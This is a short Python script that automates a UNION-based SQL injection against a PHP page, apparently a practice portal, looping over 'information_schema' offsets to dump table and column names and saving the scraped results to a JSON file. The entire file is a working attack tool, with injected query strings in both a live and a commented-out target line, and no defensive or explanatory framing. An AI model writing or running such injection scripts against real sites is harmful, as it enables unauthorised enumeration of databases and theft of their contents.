import requests
from bs4 import BeautifulSoup
import json


# target = "https://testportal.helium.sh/mod.php?kategori=teknologi&id=0 UNION SELECT 1,table_name,3,4,5,6,7 from information_schema.tables limit {},1"
# total_target = 87
target = "https://testportal.helium.sh/mod.php?kategori=teknologi&id=0%20UNION%20SELECT%201,column_name,3,4,5,6,7 from information_schema.columns limit {},1"
total_target = 415
file_name = "./list_column_helium_sh.txt"
data = []

for index_id in range(total_target+1):
    url = target.format(index_id)
    send_request = requests.get(url)
    soup = BeautifulSoup(send_request.content,'html.parser')
    find_div = soup.find("div",class_="reviews_detail")
    change_text = find_div.get_text(strip=True)
    text = change_text.replace("6Dipostkan oleh 3","")
    text = text.replace("5","")
    data.append({
        "index_id" : index_id,
        "value" : text
    })
    print(f"index : {index_id}")

with open(file_name,"w") as file:
    json.dump(data,file,indent=4)
print("Webscraping Selesai !!!!!!!")